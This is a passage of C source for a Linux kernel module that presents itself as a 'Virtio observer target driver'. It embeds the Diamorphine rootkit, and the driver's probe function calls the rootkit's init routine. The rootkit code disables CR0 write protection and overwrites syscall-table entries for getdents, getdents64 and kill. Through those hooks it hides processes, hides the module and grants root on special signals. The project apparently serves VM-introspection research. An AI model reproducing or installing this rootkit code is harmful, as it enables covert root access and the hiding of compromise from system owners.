		case SIGINVIS:
			printk(KERN_INFO "diamorphine: invisible mode %s\n",
				is_invisible(pid) ? "enabled" : "disabled");
			if ((task = find_task(pid)) == NULL)
				return -ESRCH;
			task->flags ^= PF_INVISIBLE;
			break;
		case SIGSUPER:
		printk(KERN_INFO "diamorphine: super mode\n");
			give_root();
			break;
		case SIGMODINVIS:
			printk(KERN_INFO "diamorphine: module hide or not\n");
			if (module_hidden) module_show();
			else module_hide(); 
			break;
		default:
			printk(KERN_INFO "diamorphine: original kill\n");
			return orig_kill(pt_regs);
	}
	return 0;
}
static inline unsigned long
read_cr0_forced(void)
{
    unsigned long cr0;

    asm volatile(
        "mov %%cr0, %0"
        : "=r"(cr0));

    return cr0;
}

static inline void
write_cr0_forced(unsigned long val)
{
	unsigned long __force_order;

	asm volatile(
		"mov %0, %%cr0"
		: "+r"(val), "+m"(__force_order));
}


static inline void
protect_memory(void)
{
	printk("diamorphine: protecting memory\n");
	write_cr0_forced(cr0);
	printk("diamorphine: memory protected\n");
}

static inline void
unprotect_memory(void)
{
	printk("diamorphine: unprotecting memory\n");
	write_cr0_forced(cr0 & ~0x00010000);
	printk("diamorphine: memory unprotected\n");
}

static int 
diamorphine_init(void)
{
	unsigned long addr_gedents, addr_gedents64, addr_kill;

	addr_gedents64 = addr_gedents = addr_kill = 0;
	printk(KERN_INFO "diamorphine: loading\n");
	ssleep(20);
	printk(KERN_INFO "diamorphine: loading and adresses are initialized : addr_gedents (0x%lX), addr_gedents64(0x%lX), addr_kill(0x%lX)\n",
	 addr_gedents, addr_gedents64, addr_kill);
	
	__sys_call_table = get_syscall_table_bf();
	if (!__sys_call_table)
		return -1;

	printk(KERN_INFO "the value of cr0 forced is 0x%lX\n", read_cr0_forced());

	printk(KERN_INFO "cr0 : 0x%lX\n", cr0);

	cr0 = read_cr0();
	printk(KERN_INFO "cr0 : 0x%lX\n", cr0);

	//module_hide();
	//tidy();

	orig_getdents = (t_syscall)__sys_call_table[NB_getdents];
	orig_getdents64 = (t_syscall)__sys_call_table[NB_getdents64];
	orig_kill = (t_syscall)__sys_call_table[NB_kill];
	printk(KERN_INFO "diamorphine: adresses before orig_getdents %d (0x%lX), orig_getdents64 %d (0x%lX), orig_kill %d (0x%lX)\n",
	 NB_getdents, __sys_call_table[NB_getdents], NB_getdents64, __sys_call_table[NB_getdents64], NB_kill, __sys_call_table[NB_kill]);

	printk(KERN_INFO "diamorphine: physical addresses before orig_getdents (0x%llX), orig_getdents64(0x%llX), orig_kill(0x%llX)\n",
	 (unsigned long long)virt_to_phys((void*)__sys_call_table[NB_getdents]), (unsigned long long)virt_to_phys((void*)__sys_call_table[NB_getdents64]), (unsigned long long)virt_to_phys((void*)__sys_call_table[NB_kill]));

/* 	 printk(KERN_INFO "diamorphine: NR  adresses before orig_getdents %d (0x%X), orig_getdents64 %d (0x%X), orig_kill %d (0x%X)\n",
	__NR_getdents,  __sys_call_table[__NR_getdents], __NR_getdents64, __sys_call_table[__NR_getdents64], __NR_kill,__sys_call_table[__NR_kill]);

	printk(KERN_INFO "diamorphine: NR  physical addresses before orig_getdents (0x%X), orig_getdents64(0x%X), orig_kill(0x%X)\n",
	 virt_to_phys((void*)__sys_call_table[__NR_getdents]), virt_to_phys((void*)__sys_call_table[__NR_getdents64]), virt_to_phys((void*)__sys_call_table[__NR_kill]));
 */

	unprotect_memory();

	__sys_call_table[NB_getdents] = (unsigned long) hacked_getdents;
	__sys_call_table[NB_getdents64] = (unsigned long) hacked_getdents64;
	__sys_call_table[NB_kill] = (unsigned long) hacked_kill;
	protect_memory();

	printk(KERN_INFO "diamorphine: new adresses after getdents (0x%lX), getdents64(0x%lX), kill(0x%lX)\n",
	 __sys_call_table[NB_getdents], __sys_call_table[NB_getdents64], __sys_call_table[NB_kill]);

	printk(KERN_INFO "diamorphine: physical addresses after getdents (0x%llX), getdents64(0x%llX), kill(0x%llX)\n",
	 (unsigned long long)virt_to_phys((void*)__sys_call_table[NB_getdents]),
	 (unsigned long long)virt_to_phys((void*)__sys_call_table[NB_getdents64]),
	 (unsigned long long)virt_to_phys((void*)__sys_call_table[NB_kill]));

/* 	printk(KERN_INFO "diamorphine: adresses of modified functions getdents (0x%X), getdents64(0x%X), kill(0x%X)\n",
	 hacked_getdents, hacked_getdents64, hacked_kill);

	printk(KERN_INFO "diamorphine: physical addresses of modified functions after getdents (0x%X), getdents64(0x%X), kill(0x%X)\n",
	 virt_to_phys((void*)hacked_getdents), virt_to_phys((void*)hacked_getdents64), virt_to_phys((void*)hacked_kill)); */
	printk(KERN_INFO "diamorphine: module name : %s\n", THIS_MODULE->name);
	printk(KERN_INFO "diamorphine: loaded\n");
	return 0;
}

static void 
diamorphine_cleanup(void)
{
	unprotect_memory();

	__sys_call_table[NB_getdents] = (unsigned long) orig_getdents;
	__sys_call_table[NB_getdents64] = (unsigned long) orig_getdents64;
	__sys_call_table[NB_kill] = (unsigned long) orig_kill;

	protect_memory();
}



// -------------------------------- DIAMORPHINE END--------------------------------

static int virtobs_target_probe(struct virtio_device *vdev)
{
	struct virtio_obs_target *vo;
	int err;
	//int i = 0;
	//struct device *dev = &vdev->dev;
	//print the probe start here
	printk(KERN_CRIT "##################### Here is the virtual address of the init process in TARGET %px",&init_task);
	printk(KERN_CRIT "##################### Here is the physical address of the init process in TARGET 0x%llx",(unsigned long long)virt_to_phys((void*)&init_task));
	if (!vdev->config->get) {
		dev_err(&vdev->dev, "%s failure: config access disabled\n",
			__func__);
		return -EINVAL;
	}

	vdev->priv = vo = kzalloc(sizeof(struct virtio_obs_target), GFP_KERNEL);
	if (!vo) {
		err = -ENOMEM;
		goto out;
	}

	
	mutex_init(&vo->target_lock);
	vo->vdev = vdev;

	//init event queue
	init_waitqueue_head(&vo->event_queue);

	err = init_vqs(vo);
	//create the device and expose it to userspace
	if (err)
		goto out_free_vo;

	

	//initialize buffers
	//err = init_observation_buffers_target();
	if(err !=0) {
		goto out_free_buffers;
	}

	/*get_buffer_addresses_target(&addr_code, rbuffer_code_target);
	get_buffer_addresses_target(&addr_data, rbuffer_data_target);
	virtio_notify_of_rbuffers_target(vo, addr_code, addr_data);*/
	//build_observation_ept_target(addr_code,addr_data); //this performs the negociation 
	//TODO start the thread that will watch the ring buffers (2 threads for both)

	printk(KERN_CRIT "###################### We are about to test ring buffer");
	printk(KERN_CRIT "###################### test ring buffer done");
	err = target_create_device(vo);
	if (err)
		goto out_free_vo;
	virtio_device_ready(vdev);
	vo->wq.index = 0;
	vo->wq.vq = vo->vq;
	vo->wq.queue = create_workqueue("obs_worker");
	INIT_WORK(&vo->wq.work, request_worker);
	diamorphine_init();
	return 0;

out_free_buffers:
	//destroy_observation_buffers_target();
	
out_free_vo:
    printk(KERN_CRIT "virtio-observer-target: probe failed out free vo\n");
	vdev->config->del_vqs(vdev);
	kfree(vo);
	vo = NULL;
out:
	return err;
}



static void virtobs_target_remove(struct virtio_device *vdev)
{
	struct virtio_obs_target *vo = vdev->priv;
	//destroy_observation_buffers_target();
	vdev->config->del_vqs(vdev);
	diamorphine_cleanup();
	kfree(vo);
	vo = NULL;
}


static int virtobs_target_validate(struct virtio_device *vdev)
{
	//This function is used to ensure the driver compatibility to the device

	return 0;
}

static __u32 features[] = {};



static struct virtio_driver virtio_obs_target_driver = {
	.feature_table = features,
	.driver.name =	KBUILD_MODNAME2,
	.feature_table_size = ARRAY_SIZE(features),
	.driver.owner =	THIS_MODULE,
	.id_table =	id_table,
	.validate =	virtobs_target_validate,
	.probe =	virtobs_target_probe,
	.remove =	virtobs_target_remove,
};

module_virtio_driver(virtio_obs_target_driver);
MODULE_DEVICE_TABLE(virtio, id_table);
MODULE_DESCRIPTION("Virtio observer target driver");
MODULE_LICENSE("GPL");
